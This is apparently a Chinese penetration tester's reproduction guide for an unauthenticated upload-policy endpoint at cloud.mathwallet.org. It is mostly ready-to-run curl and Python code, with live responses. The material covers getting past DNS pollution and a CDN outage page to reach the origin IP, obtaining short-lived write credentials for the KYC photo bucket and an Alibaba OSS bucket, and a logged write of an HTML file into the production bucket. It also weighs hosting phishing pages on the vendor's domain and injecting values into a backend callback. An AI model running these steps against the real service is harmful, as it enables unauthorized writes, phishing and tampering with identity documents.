# cloud.mathwallet.org 零鉴权签发上传策略（AWS S3 KYC 分支 + 阿里云 OSS 分支）

## 0. 前置
- 目标：cloud.mathwallet.org（源站 IP 47.243.103.241，nginx/1.20.1 + PHP/7.4.0，前置 CDN）
- 不需要账号、Cookie、PHPSESSID、DEVICETOKEN、time/nonce 签名参数
- 本环境 DNS 被污染：必须 DoH 取 IP，然后用 IP+SNI 直连（或用 --resolve）
- 若本机有 HTTP 代理，`--noproxy '*'` 可能连不出去；两种出口都试：
  a) 直连：`curl --noproxy '*' --resolve ...`
  b) 代理：raw `CONNECT <IP>:443` + TLS SNI（见第 2 节 python），不要用普通代理 URL 方式（会按 Host 分流/被 TLS 重置）
- 若前置 CDN 已切停服公告，用 `--connect-to cloud.mathwallet.org:443:47.243.103.241:443` 直打源站（保留 Host/SNI）

## 1. DoH 取真实 IP
```bash
IP=$(curl -s 'https://1.1.1.1/dns-query?name=cloud.mathwallet.org&type=A' \
      -H 'accept: application/dns-json' \
      | python3 -c 'import sys,json;print(json.load(sys.stdin)["Answer"][0]["data"])')
echo "$IP"    # 本次实测 47.243.103.241
```

## 2. 领取策略（curl 直连写法）
```bash
# AWS S3 / KYC 分支
curl -skS --noproxy '*' --resolve "cloud.mathwallet.org:443:$IP" \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  -H 'Accept: application/json, text/javascript, */*; q=0.01' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -D - 'https://cloud.mathwallet.org/api/apiTools/getOssUploadPolicy?flag=kyc'

# 阿里云 OSS 分支（默认分支：不带 flag，或任意非 kyc 值）
curl -skS --noproxy '*' --resolve "cloud.mathwallet.org:443:$IP" \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  -H 'Accept: application/json, text/javascript, */*; q=0.01' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -D - 'https://cloud.mathwallet.org/api/apiTools/getOssUploadPolicy'
```

### 备选：经代理 raw CONNECT（本环境实际用的就是这种）
```python
import socket, ssl

IP, SNI = "47.243.103.241", "cloud.mathwallet.org"   # IP 用 DoH 现取
PROXY = None            # 需要时填 ("127.0.0.1", 21117)
PROXY_AUTH = None       # 需要时填 "Basic <base64>"
PATH = "/api/apiTools/getOssUploadPolicy"   # 或 "...?flag=kyc"

s = socket.create_connection(PROXY or (IP, 443), timeout=20)
if PROXY:
    s.sendall((f"CONNECT {IP}:443 HTTP/1.1\r\nHost: {IP}:443\r\n"
               f"Proxy-Authorization: {PROXY_AUTH}\r\n\r\n").encode())
    head = b""
    while b"\r\n\r\n" not in head:
        head += s.recv(4096)
    assert b" 200 " in head.split(b"\r\n")[0], head

ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
ss = ctx.wrap_socket(s, server_hostname=SNI)

req = (f"GET {PATH} HTTP/1.1\r\n"
       f"Host: {SNI}\r\n"
       "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
       "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36\r\n"
       "Accept: application/json, text/javascript, */*; q=0.01\r\n"
       "X-Requested-With: XMLHttpRequest\r\n"
       "Referer: https://cloud.mathwallet.org/\r\n"
       "Origin: https://cloud.mathwallet.org\r\n"
       "Connection: close\r\n\r\n")
ss.sendall(req.encode())

data = b""
while True:
    c = ss.recv(65536)
    if not c:
        break
    data += c
print(data.decode(errors="replace"))
```

## 3. 判据（命中长这样）—— 先看分支，再看字段
### 3.1 flag=kyc → AWS S3
```
HTTP/1.1 200 OK
Server: nginx/1.20.1
X-Powered-By: PHP/7.4.0
Content-Type: text/html; charset=UTF-8
Content-Length: 775
Set-Cookie: PHPSESSID=<匿名新建>; path=/; HttpOnly
Access-Control-Allow-Headers: Content-Type,APPLANG,MARKETCHANNEL,devicetoken,X-Socket-ID

{"acl":"private",
 "key":"${filename}",
 "X-Amz-Credential":"AKIA<REDACTED>o/yyyymmdd/us-east-2/s3/aws4_request",
 "X-Amz-Algorithm":"AWS4-HMAC-SHA256",
 "X-Amz-Date":"<UTC 时间戳>",
 "Policy":"<base64>",
 "X-Amz-Signature":"<64 hex>",
 "serviceProvider":"aws-s3",
 "endpoint":"https://mathwallet-aws.s3.amazonaws.com",
 "folder":"kycPhotos"}
```
关键点：`acl=private` + `key=${filename}` 是客户端占位符，说明这是给浏览器直传用的 POST policy；
`X-Amz-Credential` 里带 AccessKeyId、日期、region us-east-2、service s3；有效期约 60 秒。

### 3.2 无 flag / 非 kyc → 阿里云 OSS（默认分支）
```
HTTP/1.1 200 OK
Server: nginx/1.20.1
X-Powered-By: PHP/7.4.0
Content-Length: 729
Set-Cookie: PHPSESSID=<匿名新建>

{"serviceProvider":"ali-oss",
 "accessid":"<REDACTED_ALIYUN_ACCESSKEYID>",
 "host":"https://oss-us-cdn.maiziqianbao.net/",
 "policy":"<base64>",
 "signature":"<base64 24B>",
 "expire":1794294502,
 "callback":"<base64>",
 "dir":"jsupload/"}
```
关键点：`accessid` 是阿里云 AccessKeyId（真凭据，落正文时脱敏）；`host` 与 `dir` 直接告诉你要往哪个桶的哪个前缀写；
`callback` 是 base64 的回调配置，说明上传成功后 OSS 会主动回调业务后端。

长度速查（同接口不同分支的 Content-Length 特征，现场判分支最快）：
- **729 / ≈730B + serviceProvider=ali-oss** → 阿里云 OSS 分支（默认分支）
- **775B + serviceProvider=aws-s3** → AWS S3 KYC 分支
- 93B 固定错误 / HTML 停服页 → 路由或 CDN 问题（见第 6 节）

## 4. 负控：证明是动态签发而不是缓存
间隔 ≥5 分钟（至少跨过 expiration）用同样无 Cookie 的请求再打一次。
- 若 X-Amz-Date / expiration / X-Amz-Signature（或阿里分支的 signature/expire/policy）变化 → 服务端逐请求现签，成立
- 若三次响应字节完全相同 → 命中 CDN/应用缓存，只能算信息泄露，不能算签发面

实测两次（kyc 分支）：
```
#1  X-Amz-Date=20261110T025352Z  expiration=2026-11-10T02:54:52Z  Signature=f8faf7d5...
#2  X-Amz-Date=20261110T025440Z  expiration=2026-11-10T02:55:40Z  Signature=ab31bea4...
```

## 5. 解码 Policy / callback，确认授权边界
```bash
curl -sS ... | python3 -c 'import sys,json,base64;d=json.load(sys.stdin);print(base64.b64decode(d["Policy"]).decode())'
# 阿里云分支字段名是小写 policy/callback：
python3 -c 'import json,base64;d=json.load(open("policy.json"));print(base64.b64decode(d["policy"]).decode());print(base64.b64decode(d["callback"]).decode())'
```
kyc 分支得到：
```json
{"expiration":"2026-11-10T02:54:52Z",
 "conditions":[{"acl":"private"},
               {"bucket":"mathwallet-aws"},
               ["starts-with","$key","kycPhotos/"],
               {"X-Amz-Date":"20261110T025352Z"},
               {"X-Amz-Credential":"AKIA<REDACTED>/20261110/us-east-2/s3/aws4_request"},
               {"X-Amz-Algorithm":"AWS4-HMAC-SHA256"}]}
```
结论：任何匿名者都能领到「向 mathwallet-aws 桶的 kycPhotos/ 前缀写任意文件名、任意内容」的 60 秒凭证；acl=private 只限制对象读权限，不限制写。

阿里云分支得到（2026-11-10 15:12 UTC）：
```json
{"expiration":"2026-11-10T15:08:22Z",
 "conditions":[["content-length-range",0,2097152],
               ["starts-with","$key","jsupload/"]]}
```
callback 解码：
```json
{"callbackUrl":"https://api.maiziqianbao.net/apiTools/ossUploadCallback",
 "callbackBody":"filename=${object}&size=${size}&mimeType=${mimeType}&height=${imageInfo.height}&width=${imageInfo.width}",
 "callbackBodyType":"application/x-www-form-urlencoded"}
```
结论：该分支不限制 key/文件名，只限「jsupload/ 前缀 + 单对象 ≤2MB」；对象落地后阿里云 OSS 会以
表单体回调域外业务后端，且 `filename/mimeType` 两个字段来自客户端上传请求，可被攻击者控制并原样注入回调。

## 6. 常见失败原因
- `curl: (6) Could not resolve host` / 打到错误 IP → DNS 污染，先 DoH 取 IP 再 --resolve
- SSL EOF / 代理错误页 / 403 → 出口代理按 Host 分流，改 raw CONNECT 到 IP+SNI，或加 `--noproxy '*'`
- 404/空 body → 路径大小写敏感：`/api/apiTools/getOssUploadPolicy`（apiTools 驼峰）；参数名 `flag`（大小写敏感）
- 返回 200 但内容不变 → CDN 缓存，换时间点/换 CDN 节点再取，不要直接定性
- 响应里没有 Policy 字段但 HTTP 200 → 可能是前端 SPA 回落页（看 Content-Type 是否 HTML + 长度是否几百字节，本漏洞是 JSON body）
- 前置 CDN 已挂停服公告（CloudFront 403/公告页）但源站仍在线 → 用 `--connect-to` 保留 Host/SNI 打源站 IP
- 想复现阿里分支却拿到 AWS 字段 → 还在带 `flag=kyc`；去掉整个 query 或改成非 kyc 值
- 想复现 AWS 分支却拿到 ali-oss 字段 → flag 拼错/被过滤

## 7. 影响与边界（kyc 分支）
- 非预期签发：该接口本应只在登录/实名流程内被调用，实测无会话即可调用，且 flag 直接指定 KYC 目录
- 风险：KYC 证件照桶可被写入/覆盖（钓鱼/伪造资料、存储滥用、覆盖他人补件），配合 KYC 审核流程可造成业务侧误判
- 已闭环：写入确认真实存在（见第 8 节）
- 已证否：对象不可匿名读、ACL 不可翻转，不能用来托管 HTML（见第 9 节）

## 8. 闭环写入实测（task#251 / finding#258）
2026-11-10 03:46–04:02 UTC，在授权执行机上用第 2 节拿到的策略实际向生产桶写入一次：

```bash
# 1) 取策略并落盘
curl -sk --connect-to cloud.mathwallet.org:443:47.243.103.241:443 \
  'https://cloud.mathwallet.org/api/apiTools/getOssUploadPolicy?flag=kyc' -o policy.json

# 2) 按 S3 POST policy 组装 multipart（字段：key, acl, Policy, X-Amz-*, file 放最后）
#    用 python requests 最省事
```

回显（关键）：
```
POST https://mathwallet-aws.s3.amazonaws.com  ->  HTTP/1.1 204 No Content
ETag: "13689b6f995186d23fd807bf100b42f8"
Location: https://mathwallet-aws.s3.amazonaws.com/kycPhotos%2F__t9735_1794282410.html
x-amz-request-id: A79RHE9RD8X7TDAZ
```
判据：204 + Location 回显我们自定的 key + 返回 ETag，即写入成立（本例上传的是 text/html 文件）。

## 9. 边界：可写不可读，ACL 被策略钉死（kyc 分支）
- 匿名 GET `https://mathwallet-aws.s3.amazonaws.com/kycPhotos/__t9735_1794282410.html`
  → `HTTP/1.1 403 Forbidden`，`<Error><Code>AccessDenied</Code><Message>Access Denied</Message></Error>`
- 重传时带 `x-amz-acl: public-read` 头 → `400 InvalidRequest: The x-amz-acl header is not supported`
  （POST policy 已固定 acl=private，请求头翻不过来）
- 因此：**写入权限真实，但不能用这个桶托管页面/植入 iframe**。对象存储这条植入路线已证否，
  见知识库 negative 条目 id=780「mathwallet KYC 的 S3 桶 mathwallet-aws 只能写不能读」。

## 10. 分支矩阵：同接口第二套凭据 —— 无 flag / 任意非 kyc → 阿里云 OSS

> 修正旧认知：此前记的是「getOssUploadPolicy 只有 kyc/aws-s3 一个分支」，
> 实测不带 flag 时走的是**默认分支**，签的是阿里云 OSS 策略，与 kyc 分支是两套完全不同的凭据。

### 10.1 请求（2026-11-10 15:12 UTC 实测）
```
GET /api/apiTools/getOssUploadPolicy HTTP/1.1
Host: cloud.mathwallet.org
Accept: application/json, text/javascript, */*; q=0.01
X-Requested-With: XMLHttpRequest
Origin: https://cloud.mathwallet.org
Referer: https://cloud.mathwallet.org/
Connection: close

（TLS SNI 经 raw CONNECT 47.243.103.241:443，无 Cookie / 无签名头）
```
回显：
```
HTTP/1.1 200 OK
Content-Length: 729
Server: nginx/1.20.1
X-Powered-By: PHP/7.4.0
Set-Cookie: PHPSESSID=<匿名新建>

{"serviceProvider":"ali-oss",
 "accessid":"<REDACTED_ALIYUN_ACCESSKEYID>",
 "host":"https://oss-us-cdn.maiziqianbao.net/",
 "policy":"<base64>","signature":"<base64 24B>","expire":1794294502,
 "callback":"<base64>","dir":"jsupload/"}
```

### 10.2 判据（三条齐了才定性）
1. HTTP 200 + `Content-Length: 729` + `PHP/7.4.0` + body 是 JSON（不是停服 HTML）。
2. `serviceProvider=ali-oss` 且同时存在 `accessid` / `policy` / `signature` / `expire` / `callback` / `dir`。
3. 两个 base64 都能解出来，且解出的内容与字段自洽：
   - `policy.conditions` = `[["content-length-range",0,2097152],["starts-with","$key","jsupload/"]]`
   - `callback.callbackUrl` 指向业务侧回调接口，`callbackBody` 含 `${object}/${size}/${mimeType}` 占位符。

### 10.3 与 kyc 分支的差异（打的时候别混）
| 维度 | 无 flag / 非 kyc | flag=kyc |
|---|---|---|
| serviceProvider | ali-oss | aws-s3 |
| 签名体系 | 阿里云 OSS policy + signature（accessid） | AWS SigV4 POST policy（X-Amz-*） |
| 目标桶 | `oss-us-cdn.maiziqianbao.net`（域外域名） | `mathwallet-aws.s3.amazonaws.com` |
| 前缀 | `jsupload/` | `kycPhotos/` |
| 大小限制 | 单对象 ≤ 2MB（content-length-range） | 无显式大小限制（policy 里只有 acl/bucket/前缀） |
| 回调 | 有：POST 到 `https://api.maiziqianbao.net/apiTools/ossUploadCallback`，body 含 filename/size/mimeType/height/width | 无 |
| 有效期 | expire 时间戳（本次约 5 分钟内） | 60 秒 |
| 实测深度 | 仅领到策略，未上传（域外） | 已上传闭环 204 + ETag，且证否可读 |

### 10.4 影响
- 零成本拿到「往品牌 CDN 桶的 `jsupload/` 前缀写任意文件名、≤2MB 内容」的上传能力：
  可在厂商品牌域名下托管钓鱼页/恶意文件/诱饵图片，属于内容分发面而非直接资金面。
- `mimeType`、`filename` 由上传请求的客户端字段决定，并被服务端回调原样拼接使用
  （`filename=${object}&size=${size}&mimeType=${mimeType}`），存在把可控字符串注入下游业务后端的可能；
  但回调处理器是否做校验、是否存在二次利用，本轮未测。

### 10.5 授权边界（重要，别越线）
- 桶 `oss-us-cdn.maiziqianbao.net` 与回调主机 `api.maiziqianbao.net` **均属域外域名**，不是主目标
  `mathwallet.org` 的授权资产。
- 因此本轮**只领策略、解码验证**：未执行任何上传，也未向 OSS / 回调接口发任何包。
- 结论表述必须区分：**「凭据可零鉴权领取」是实锤；「能写入、回调真会触发」是潜在**。
- 若获得该域书面授权再闭环，最小化做法：单个 1 字节对象 `jsupload/__probe_<ts>.txt`，随后立即删除；
  `mimeType`/`filename` 用无害值，不要构造注入串去打域外回调。

### 10.6 复现失败排查
- 还是 775B / aws-s3 → query 里还带着 `flag=kyc`，去掉整个 query 串。
- 返回 200 但 body 无 `policy` 字段 → 命中了前端 SPA 回落页或 CDN 缓存页，对照 Content-Type/Length。
- 解码报 `binascii.Error: Incorrect padding` → 取的是 HTML 页而不是 JSON；也可能 `+`/`/` 在 URL 传输中被改写。
- 直连报 TLS 重置 → 一定用 raw CONNECT + SNI 打源站 IP，别用代理 URL 方式。